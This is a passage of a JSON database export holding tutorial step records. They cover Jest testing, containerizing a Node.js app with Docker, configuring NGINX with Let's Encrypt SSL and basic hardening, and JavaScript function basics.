      "$date": "2024-11-14T17:10:35.643Z"
    }
  },
  {
    "_id": {
      "$oid": "67362f3b5db4f48783e1c9bc"
    },
    "type": "text",
    "asc_index": 12,
    "title": "8. Summary",
    "value": "<ul><li>Set up Jest in a Node.js project.</li>\n<li>Write basic tests for functions.</li>\n<li>Test synchronous and asynchronous code.</li>\n<li>Mock functions and external dependencies.</li>\n<li>Generate a code coverage report.</li></ul>",
    "before_description": "In this tutorial, you learned how to:",
    "after_description": "Jest is a powerful tool, and this tutorial just scratches the surface. \nYou can explore more advanced features like snapshots, custom matchers, and integration tests as you grow more comfortable with Jest.\n\n\nFeel free to explore Jest's official documentation for more advanced topics:\nhttps://jestjs.io/docs/en/getting-started\n\n\nGood luck with your testing! 🚀",
    "createdAt": {
      "$date": "2024-11-14T17:11:23.497Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T17:11:45.949Z"
    }
  },
  {
    "_id": {
      "$oid": "67363dc95db4f48783e1c9bd"
    },
    "type": "command",
    "asc_index": 0,
    "title": "Step 1: Install Docker",
    "value": "docker --version",
    "before_description": "First, you need to install Docker on your machine. Follow the instructions for your operating system:\n\n    <ul><li>Windows: Docker Desktop for Windows</li>\n    <li>macOS: Docker Desktop for macOS</li>\n    <li>Linux: Install Docker Engine on Linux</li></ul>\n\nAfter installation, verify that Docker is working by running the following command in your terminal:",
    "after_description": "You should see the Docker version if everything is installed correctly.",
    "createdAt": {
      "$date": "2024-11-14T18:13:29.719Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:13:29.719Z"
    }
  },
  {
    "_id": {
      "$oid": "67363df45db4f48783e1c9be"
    },
    "type": "command",
    "asc_index": 1,
    "title": "Step 2: Create a Simple Node.js Application",
    "value": "mkdir node-docker-example\ncd node-docker-example\n",
    "before_description": "Let's create a simple Node.js application that we can run inside a Docker container.\n\n    1 Create a new directory for the project:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T18:14:12.070Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:14:12.070Z"
    }
  },
  {
    "_id": {
      "$oid": "67363e0a5db4f48783e1c9bf"
    },
    "type": "command",
    "asc_index": 2,
    "title": "",
    "value": "npm init -y",
    "before_description": "2 Initialize a new Node.js project:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T18:14:34.111Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:14:34.111Z"
    }
  },
  {
    "_id": {
      "$oid": "67363e1b5db4f48783e1c9c0"
    },
    "type": "code",
    "asc_index": 3,
    "title": "",
    "value": "// index.js\nconst http = require('http');\n\nconst hostname = '0.0.0.0';\nconst port = 3000;\n\nconst server = http.createServer((req, res) => {\n  res.statusCode = 200;\n  res.setHeader('Content-Type', 'text/plain');\n  res.end('Hello, Docker World!\\n');\n});\n\nserver.listen(port, hostname, () => {\n  console.log(`Server running at http://${hostname}:${port}/`);\n});",
    "before_description": "3 Create an index.js file with a basic Node.js server:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T18:14:51.268Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:14:51.268Z"
    }
  },
  {
    "_id": {
      "$oid": "67363e2a5db4f48783e1c9c1"
    },
    "type": "code",
    "asc_index": 4,
    "title": "",
    "value": "{\n  \"name\": \"node-docker-example\",\n  \"version\": \"1.0.0\",\n  \"description\": \"Node.js app to run inside Docker\",\n  \"main\": \"index.js\",\n  \"scripts\": {\n    \"start\": \"node index.js\"\n  },\n  \"dependencies\": {}\n}",
    "before_description": "4 Create a package.json file with the following content (ensure start script is defined):",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T18:15:06.821Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:15:06.821Z"
    }
  },
  {
    "_id": {
      "$oid": "67363e9a5db4f48783e1c9c2"
    },
    "type": "code",
    "asc_index": 5,
    "title": "Step 3: Create a Dockerfile",
    "value": "# Use the official Node.js image from the Docker Hub\nFROM node:16\n\n# Set the working directory inside the container\nWORKDIR /usr/src/app\n\n# Copy package.json and package-lock.json to install dependencies\nCOPY package*.json ./\n\n# Install the dependencies\nRUN npm install\n\n# Copy the rest of the application files\nCOPY . .\n\n# Expose the application port (3000)\nEXPOSE 3000\n\n# Define the command to run your app\nCMD [\"npm\", \"start\"]",
    "before_description": "Now, let's create a Dockerfile, which contains instructions for building a Docker image for our Node.js app.\n\n1 Create a new file named Dockerfile (no extension):",
    "after_description": "Explanation:\n\n    <ul><li>FROM node:16: This pulls the official Node.js image version 16 from Docker Hub.</li>\n    <li>WORKDIR /usr/src/app: This sets the working directory inside the container where the app will be stored.</li>\n    <li>COPY package*.json ./: This copies package.json and package-lock.json into the container to install the dependencies.</li>\n    <li>RUN npm install: Installs the app's dependencies.</li>\n    <li>COPY . .: Copies the rest of the application files into the container.</li>\n    <li>EXPOSE 3000: Exposes port 3000 to access the app from outside the container.</li>\n    <li>CMD [\"npm\", \"start\"]: Runs the application using the npm start command.</li></ul>",
    "createdAt": {
      "$date": "2024-11-14T18:16:58.187Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:16:58.187Z"
    }
  },
  {
    "_id": {
      "$oid": "67363eba5db4f48783e1c9c3"
    },
    "type": "command",
    "asc_index": 6,
    "title": "Step 4: Build the Docker Image",
    "value": "docker build -t node-docker-example .",
    "before_description": "Now that we have our Dockerfile, let's build the Docker image.\n\n1 In the project directory, run the following command:",
    "after_description": "This command will:\n\n    Build a Docker image using the current directory (.).\n    Tag the image as node-docker-example.",
    "createdAt": {
      "$date": "2024-11-14T18:17:30.412Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:17:30.412Z"
    }
  },
  {
    "_id": {
      "$oid": "67363ecd5db4f48783e1c9c4"
    },
    "type": "code",
    "asc_index": 7,
    "title": "",
    "value": "docker images",
    "before_description": "2 Once the build process is complete, you should see an image listed when you run:",
    "after_description": "The output will list all available Docker images, including the node-docker-example image.",
    "createdAt": {
      "$date": "2024-11-14T18:17:49.752Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:17:49.752Z"
    }
  },
  {
    "_id": {
      "$oid": "67363f175db4f48783e1c9c5"
    },
    "type": "command",
    "asc_index": 8,
    "title": "Step 5: Run the Docker Container",
    "value": "docker run -p 3000:3000 node-docker-example",
    "before_description": "To run the Docker container from the image we just created, use the following command:",
    "after_description": "\nExplanation:\n    <ul><li>-p 3000:3000: This maps port 3000 of your local machine to port 3000 inside the container (the port the Node.js app is listening on).</li>\n    <li>node-docker-example: This is the name of the image we built.</li></ul>\nOnce the container is running, open your browser and go to http://localhost:3000. You should see the message \"Hello, Docker World!\"",
    "createdAt": {
      "$date": "2024-11-14T18:19:03.026Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:25:52.140Z"
    }
  },
  {
    "_id": {
      "$oid": "67363f3e5db4f48783e1c9c6"
    },
    "type": "command",
    "asc_index": 9,
    "title": "Step 6: Push the Docker Image to Docker Hub (Optional)",
    "value": "docker login",
    "before_description": "If you want to share your Docker image, you can push it to Docker Hub.\n\n1 First, log in to Docker Hub:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T18:19:42.689Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:19:42.689Z"
    }
  },
  {
    "_id": {
      "$oid": "67363f4e5db4f48783e1c9c7"
    },
    "type": "command",
    "asc_index": 10,
    "title": "",
    "value": "docker tag node-docker-example <your-username>/node-docker-example",
    "before_description": "2 Tag your image with your Docker Hub username:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T18:19:58.970Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:19:58.970Z"
    }
  },
  {
    "_id": {
      "$oid": "67363f8b5db4f48783e1c9c8"
    },
    "type": "command",
    "asc_index": 11,
    "title": "",
    "value": "docker push <your-username>/node-docker-example",
    "before_description": "3 Push the image to Docker Hub:",
    "after_description": "Replace &lt;your-username&gt; with your Docker Hub username.",
    "createdAt": {
      "$date": "2024-11-14T18:20:59.862Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:21:12.835Z"
    }
  },
  {
    "_id": {
      "$oid": "67363fac5db4f48783e1c9c9"
    },
    "type": "code",
    "asc_index": 12,
    "title": "Step 7: Using Docker Compose for Multi-Container Applications (Optional)",
    "value": "version: '3'\nservices:\n  app:\n    build: .\n    ports:\n      - \"3000:3000\"\n    volumes:\n      - .:/usr/src/app\n    environment:\n      NODE_ENV: development",
    "before_description": "For more complex applications, you might need to run multiple containers (e.g., a Node.js app and a database). Docker Compose simplifies this process.\n\n1 Create a docker-compose.yml file:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T18:21:32.441Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:21:32.441Z"
    }
  },
  {
    "_id": {
      "$oid": "67363fda5db4f48783e1c9ca"
    },
    "type": "command",
    "asc_index": 13,
    "title": "",
    "value": "docker-compose up",
    "before_description": "2 Run the application with Docker Compose:",
    "after_description": "This command will:\n\n    <ul><li>Build the Docker image based on the Dockerfile.</li>\n    <li>Start the container and expose the app on port 3000.</li></ul>",
    "createdAt": {
      "$date": "2024-11-14T18:22:18.371Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:22:18.371Z"
    }
  },
  {
    "_id": {
      "$oid": "67363fe85db4f48783e1c9cb"
    },
    "type": "command",
    "asc_index": 14,
    "title": "",
    "value": "docker-compose down",
    "before_description": "To stop the application, use:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T18:22:32.740Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:22:32.740Z"
    }
  },
  {
    "_id": {
      "$oid": "673640005db4f48783e1c9cc"
    },
    "type": "command",
    "asc_index": 15,
    "title": "Step 8: Clean Up",
    "value": "docker container prune",
    "before_description": "After you're done with the tutorial, don't forget to clean up your containers and images.\n\n1 To remove all stopped containers:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T18:22:56.256Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:22:56.256Z"
    }
  },
  {
    "_id": {
      "$oid": "673640095db4f48783e1c9cd"
    },
    "type": "command",
    "asc_index": 16,
    "title": "",
    "value": "docker image prune -a",
    "before_description": "2 To remove all unused images:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T18:23:05.841Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:23:05.841Z"
    }
  },
  {
    "_id": {
      "$oid": "673640425db4f48783e1c9ce"
    },
    "type": "text",
    "asc_index": 17,
    "title": "Conclusion",
    "value": "In this tutorial, you have learned how to:\n<ul><li>Set up a Node.js application.</li>\n    <li>Create a Dockerfile to containerize the app.</li>\n    <li>Build and run Docker containers.</li>\n    <li>Optionally push Docker images to Docker Hub.</li>\n    <li>Optionally use Docker Compose for managing multi-container applications.</li></ul>\n\nDocker is a powerful tool for creating consistent environments for your applications, and mastering Docker is essential for modern software development.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T18:24:02.702Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:26:53.806Z"
    }
  },
  {
    "_id": {
      "$oid": "673641145db4f48783e1c9cf"
    },
    "type": "text",
    "asc_index": 18,
    "title": "",
    "value": "Happy coding and enjoy Dockerizing your applications! 🚀",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T18:27:32.407Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T18:27:32.407Z"
    }
  },
  {
    "_id": {
      "$oid": "673645635db4f48783e1c9d0"
    },
    "type": "text",
    "asc_index": 0,
    "title": "What is NGINX?",
    "value": "1. Web Server: It serves static files like HTML, CSS, JavaScript, and images directly to a user's browser.\n2. Reverse Proxy: It sits in front of your backend applications (like Node.js, Python, or PHP) and forwards incoming internet traffic to them safely.\n3. Load Balancer: When your website grows, NGINX distributes incoming visitors across multiple servers so no single server gets overwhelmed.",
    "before_description": "NGINX is open-source software that primarily functions in three ways:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T18:45:55.310Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:19:59.785Z"
    }
  },
  {
    "_id": {
      "$oid": "6739eaf5d9565b3898e30298"
    },
    "type": "command",
    "asc_index": 1,
    "title": "",
    "value": "sudo yum install nginx",
    "before_description": "1.2: Install NGINX on CentOS/RHEL-based systems",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:09:09.514Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:09:09.514Z"
    }
  },
  {
    "_id": {
      "$oid": "6739eb06d9565b3898e30299"
    },
    "type": "command",
    "asc_index": 2,
    "title": "",
    "value": "sudo systemctl start nginx\nsudo systemctl enable nginx",
    "before_description": "After installation, you can start the NGINX service and enable it to start on boot:",
    "after_description": "Now, you can verify that NGINX is running by visiting your server’s IP address or domain name in the browser (e.g., http://your-server-ip/). You should see the default NGINX welcome page.",
    "createdAt": {
      "$date": "2024-11-17T13:09:26.800Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:09:26.800Z"
    }
  },
  {
    "_id": {
      "$oid": "6739eb5bd9565b3898e3029a"
    },
    "type": "command",
    "asc_index": 3,
    "title": "Step 2: Basic Configuration of NGINX for Your Website",
    "value": "sudo nano /etc/nginx/sites-available/applix.info",
    "before_description": "Now, we’ll configure NGINX to serve your website applix.info. \nAssuming your website's files are located in the /var/www/applix.info directory (you can adjust this based on where your actual website files are stored), here’s how you can configure NGINX:\n\n2.1: Create a New Configuration File for Your Website\n\nNavigate to the sites-available directory and create a new config file for your website.\n",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:10:51.324Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:10:51.324Z"
    }
  },
  {
    "_id": {
      "$oid": "6739eb8ad9565b3898e3029b"
    },
    "type": "code",
    "asc_index": 4,
    "title": "",
    "value": "server {\n    listen 80;\n    server_name applix.info www.applix.info;\n\n    root /var/www/applix.info;\n    index index.html index.htm index.php;\n\n    # Log settings (Optional)\n    access_log /var/log/nginx/applix_info_access.log;\n    error_log /var/log/nginx/applix_info_error.log;\n\n    location / {\n        try_files $uri $uri/ =404;\n    }\n\n    # Additional settings for PHP (if you're using PHP)\n    location ~ \\.php$ {\n        include snippets/fastcgi-php.conf;\n        fastcgi_pass unix:/var/run/php/php7.4-fpm.sock; # Adjust PHP version if necessary\n        fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;\n        include fastcgi_params;\n    }\n}",
    "before_description": "In this configuration file, you can define the server block for your site. Here's an example configuration:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:11:38.879Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:11:38.879Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ebcbd9565b3898e3029c"
    },
    "type": "text",
    "asc_index": 5,
    "title": "Explanation:",
    "value": "<ul><li>listen 80;: The server listens on port 80 (HTTP).</li>\n<li>server_name applix.info www.applix.info;: This is the domain name for your website.</li>\n<li>root /var/www/applix.info;: The root directory where your website files are stored.</li>\n<li>index: Default files to load (e.g., index.html, index.php).</li>\n<li>location /: Defines how to handle requests to your site. In this case, it will check if the requested file exists, and if not, it will return a 404 error.</li>\n<li>If you're using PHP, there's a location block to process PHP files using PHP-FPM.</li>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:12:43.572Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:12:43.572Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ebded9565b3898e3029d"
    },
    "type": "command",
    "asc_index": 6,
    "title": "",
    "value": "sudo ln -s /etc/nginx/sites-available/applix.info /etc/nginx/sites-enabled/",
    "before_description": "2.2: Enable the Configuration for Your Website",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:13:02.088Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:13:02.088Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ebf1d9565b3898e3029e"
    },
    "type": "command",
    "asc_index": 7,
    "title": "",
    "value": "sudo nginx -t",
    "before_description": "2.3: Test NGINX Configuration\n\nBefore restarting NGINX, you should test that your configuration file syntax is correct.",
    "after_description": "If the test passes, you should see syntax is ok and test is successful.",
    "createdAt": {
      "$date": "2024-11-17T13:13:21.666Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:13:21.666Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ec09d9565b3898e3029f"
    },
    "type": "command",
    "asc_index": 8,
    "title": "",
    "value": "sudo systemctl restart nginx",
    "before_description": "2.4: Restart NGINX\n\nAfter successfully configuring your website, restart NGINX to apply the changes:",
    "after_description": "Now, your website should be accessible by visiting http://applix.info in your browser.",
    "createdAt": {
      "$date": "2024-11-17T13:13:45.314Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:13:45.314Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ec31d9565b3898e302a0"
    },
    "type": "text",
    "asc_index": 9,
    "title": "Step 3: Set Up SSL with Let's Encrypt for HTTPS",
    "value": "3.1: Install Certbot and NGINX Plugin\n\nCertbot is a tool to automatically get and renew SSL certificates from Let's Encrypt. You need to install Certbot and its NGINX plugin.",
    "before_description": "It's essential to secure your website with SSL (HTTPS). We'll use Let's Encrypt to get a free SSL certificate and set it up with NGINX.\n",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:14:25.850Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:14:25.850Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ec3fd9565b3898e302a1"
    },
    "type": "command",
    "asc_index": 10,
    "title": "",
    "value": "sudo apt install certbot python3-certbot-nginx",
    "before_description": "For Ubuntu/Debian systems:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:14:39.807Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:14:39.807Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ec4ed9565b3898e302a2"
    },
    "type": "command",
    "asc_index": 11,
    "title": "",
    "value": "sudo yum install certbot python3-certbot-nginx",
    "before_description": "For CentOS/RHEL:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:14:54.048Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:14:54.048Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ec76d9565b3898e302a3"
    },
    "type": "command",
    "asc_index": 12,
    "title": "",
    "value": "sudo certbot --nginx -d applix.info -d www.applix.info",
    "before_description": "3.2: Obtain an SSL Certificate for Your Domain\n\nNow, run the following command to obtain an SSL certificate for your website:",
    "after_description": "Certbot will automatically configure NGINX to use SSL, and it will modify your NGINX configuration to include HTTPS.",
    "createdAt": {
      "$date": "2024-11-17T13:15:34.438Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:15:34.438Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ec88d9565b3898e302a4"
    },
    "type": "text",
    "asc_index": 13,
    "title": "",
    "value": "3.3: Confirm SSL Installation\n\nAfter Certbot completes the SSL installation, your website will be available over HTTPS. Test it by navigating to https://applix.info in a browser. You should see the SSL padlock indicating that the connection is secure.\n\n3.4: Automatic SSL Certificate Renewal\n\nLet’s Encrypt SSL certificates are only valid for 90 days. Certbot can automatically renew them for you.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:15:52.146Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:15:52.146Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ec97d9565b3898e302a5"
    },
    "type": "command",
    "asc_index": 14,
    "title": "",
    "value": "sudo crontab -e",
    "before_description": "To ensure automatic renewal, add a cron job to check and renew the certificate:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:16:07.991Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:16:07.991Z"
    }
  },
  {
    "_id": {
      "$oid": "6739eca8d9565b3898e302a6"
    },
    "type": "command",
    "asc_index": 15,
    "title": "",
    "value": "0 0,12 * * * certbot renew --quiet",
    "before_description": "Add the following line to run the Certbot renewal process twice a day:",
    "after_description": "This cron job will ensure that your SSL certificate is automatically renewed without you having to manually intervene.",
    "createdAt": {
      "$date": "2024-11-17T13:16:24.872Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:16:24.872Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ecd6d9565b3898e302a7"
    },
    "type": "code",
    "asc_index": 16,
    "title": "Step 4: Redirect HTTP to HTTPS",
    "value": "server {\n    listen 80;\n    server_name applix.info www.applix.info;\n    return 301 https://$host$request_uri;\n}",
    "before_description": "While Certbot automatically configures SSL, if you want to force all traffic to be redirected to HTTPS (which is a best practice), you can add the following redirection to your NGINX configuration file:\n\nIn your /etc/nginx/sites-available/applix.info file, add the following block before the HTTPS server block:",
    "after_description": "This will ensure that any request coming in over HTTP (port 80) is redirected to HTTPS (port 443).",
    "createdAt": {
      "$date": "2024-11-17T13:17:10.478Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:17:10.478Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ecf1d9565b3898e302a8"
    },
    "type": "text",
    "asc_index": 17,
    "title": "Step 5: Secure NGINX Configuration",
    "value": "Once you have your SSL certificate set up, you may want to further harden your NGINX configuration to ensure better security. Here are some recommendations for improving the security of your NGINX server:",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:17:37.679Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:17:37.679Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ed44d9565b3898e302a9"
    },
    "type": "code",
    "asc_index": 18,
    "title": "",
    "value": "ssl_protocols TLSv1.2 TLSv1.3;\nssl_ciphers 'TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384';\nssl_prefer_server_ciphers on;",
    "before_description": "1 Disable SSLv3 and weak ciphers: In your NGINX SSL configuration (within the HTTPS server block), add the following:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:19:00.771Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:19:20.373Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ed68d9565b3898e302aa"
    },
    "type": "code",
    "asc_index": 19,
    "title": "",
    "value": "add_header Strict-Transport-Security \"max-age=31536000; includeSubDomains; preload\" always;\n",
    "before_description": "2. HTTP Strict Transport Security (HSTS): Add the following header to your NGINX HTTPS server block to tell browsers to always use HTTPS for your site:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:19:36.996Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:19:36.996Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ed74d9565b3898e302ab"
    },
    "type": "code",
    "asc_index": 20,
    "title": "",
    "value": "if ($request_method !~ ^(GET|POST|HEAD)$ ) {\n    return 444;\n}",
    "before_description": "3 Disable unwanted HTTP methods: To protect against certain HTTP request methods, you can disable methods like DELETE, TRACE, and OPTIONS:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:19:48.632Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:19:48.632Z"
    }
  },
  {
    "_id": {
      "$oid": "6739ed86d9565b3898e302ac"
    },
    "type": "code",
    "asc_index": 21,
    "title": "",
    "value": "limit_req_zone $binary_remote_addr zone=one:10m rate=10r/s;",
    "before_description": "4 Limit Request Rate: To prevent DoS attacks, consider adding rate limiting to your server:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T13:20:06.672Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:20:06.672Z"
    }
  },
  {
    "_id": {
      "$oid": "6739edd7d9565b3898e302ad"
    },
    "type": "text",
    "asc_index": 22,
    "title": "Conclusion",
    "value": "Key Points:\n\n    <ul><li>NGINX is a powerful, high-performance web server that can handle traffic efficiently.</li>\n    <li>Configuring HTTP and HTTPS on your site is essential for both security and SEO.</li>\n    <li>Using Let's Encrypt provides you with free SSL certificates.</li>\n    <li>Proper security configurations like HSTS, disabling weak ciphers, and limiting HTTP methods can further protect your site.</li></ul>\n\n",
    "before_description": "At this point, you’ve successfully configured NGINX to serve your website https://www.applix.info with both HTTP and HTTPS (SSL). You’ve also set up Let's Encrypt for free SSL certificates and made a few security enhancements to protect your server and your users.",
    "after_description": "Let me know if you need help with anything else! 😊 aungkyawnyunt2004@gmail.com \nhappy codding.😊",
    "createdAt": {
      "$date": "2024-11-17T13:21:27.258Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T13:21:27.258Z"
    }
  },
  {
    "_id": {
      "$oid": "673a1683d9565b3898e302ae"
    },
    "type": "code",
    "asc_index": 0,
    "title": "1. Function Declaration (Function Statement)",
    "value": "function myFunction(param1, param2) {\n  return param1 + param2;\n}\nconsole.log(myFunction(2, 3)); // 5",
    "before_description": "A function declaration defines a function with a specified name and can be called before it’s defined (due to hoisting).",
    "after_description": null,
    "createdAt": {
      "$date": "2024-11-17T16:14:59.926Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:14:59.926Z"
    }
  },
  {
    "_id": {
      "$oid": "673a1691d9565b3898e302af"
    },
    "type": "code",
    "asc_index": 1,
    "title": "2. Function Expression",
    "value": "const add = function(param1, param2) {\n  return param1 + param2;\n};\nconsole.log(add(2, 3)); // 5",
    "before_description": "A function expression defines a function as part of a larger expression (it does not get hoisted).",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:15:13.554Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:15:13.554Z"
    }
  },
  {
    "_id": {
      "$oid": "673a16aad9565b3898e302b0"
    },
    "type": "code",
    "asc_index": 2,
    "title": "3. Arrow Functions (ES6)",
    "value": "const add = (a, b) => a + b;\nconsole.log(add(2, 3)); // 5\n\nconst greet = name => `Hello, ${name}`;\nconsole.log(greet('Kevin')); // Hello, Kevin\n",
    "before_description": "Arrow functions are a shorter syntax for writing functions. They also don’t have their own this context.",
    "after_description": "<ul><li>No this binding: Arrow functions inherit the this value from the surrounding code.</li>\n<li>No arguments object: They don’t have the arguments object, so for variable arguments, rest parameters should be used.</li></ul>",
    "createdAt": {
      "$date": "2024-11-17T16:15:38.638Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:16:18.604Z"
    }
  },
  {
    "_id": {
      "$oid": "673a16f0d9565b3898e302b1"
    },
    "type": "code",
    "asc_index": 3,
    "title": "4. Function Parameters",
    "value": "function greet(name = 'Guest') {\n  console.log(`Hello, ${name}`);\n}\ngreet(); // Hello, Guest\ngreet('Alice'); // Hello, Alice",
    "before_description": "Default Parameters\n\nYou can provide default values for function parameters.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:16:48.952Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:16:48.952Z"
    }
  },
  {
    "_id": {
      "$oid": "673a1700d9565b3898e302b2"
    },
    "type": "code",
    "asc_index": 4,
    "title": "",
    "value": "function sum(...args) {\n  return args.reduce((acc, current) => acc + current, 0);\n}\nconsole.log(sum(1, 2, 3, 4)); // 10",
    "before_description": "Rest Parameters (...args)\n\nRest parameters allow you to represent an indefinite number of arguments as an array.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:17:04.079Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:17:04.079Z"
    }
  },
  {
    "_id": {
      "$oid": "673a170ad9565b3898e302b3"
    },
    "type": "code",
    "asc_index": 5,
    "title": "",
    "value": "function greet({ name, age }) {\n  console.log(`Hello, ${name}, you are ${age} years old.`);\n}\ngreet({ name: 'Alice', age: 30 }); // Hello, Alice, you are 30 years old.",
    "before_description": "Destructuring Parameters\n\nYou can use destructuring to extract values from objects or arrays in function parameters.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:17:14.483Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:17:14.483Z"
    }
  },
  {
    "_id": {
      "$oid": "673a172ed9565b3898e302b4"
    },
    "type": "code",
    "asc_index": 6,
    "title": "5. Function Scope",
    "value": "let globalVar = 'I am global'; // global scope\nfunction myFunc() {\n  let localVar = 'I am local'; // local scope\n  console.log(globalVar); // accessible\n  console.log(localVar); // accessible\n}\nmyFunc();\nconsole.log(localVar); // Error: localVar is not defined\n",
    "before_description": "Global Scope vs Local Scope\n\n    <ul><li>Global Scope: Variables/functions declared outside of any function or block are in the global scope.</li>\n    <li>Local Scope: Variables declared inside a function are local to that function.</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:17:50.931Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:17:50.931Z"
    }
  },
  {
    "_id": {
      "$oid": "673a1746d9565b3898e302b5"
    },
    "type": "code",
    "asc_index": 7,
    "title": "6. Hoisting",
    "value": "console.log(foo()); // 5\nfunction foo() {\n  return 5;\n}",
    "before_description": "Function declarations are hoisted to the top, so you can call the function before it’s defined.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:18:14.641Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:18:14.641Z"
    }
  },
  {
    "_id": {
      "$oid": "673a1751d9565b3898e302b6"
    },
    "type": "code",
    "asc_index": 8,
    "title": "",
    "value": "console.log(bar()); // Error: bar is not a function\nvar bar = function() {\n  return 10;\n};",
    "before_description": "However, function expressions are not hoisted:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:18:25.777Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:18:25.777Z"
    }
  },
  {
    "_id": {
      "$oid": "673a177cd9565b3898e302b7"
    },
    "type": "code",
    "asc_index": 9,
    "title": "7. this Keyword",
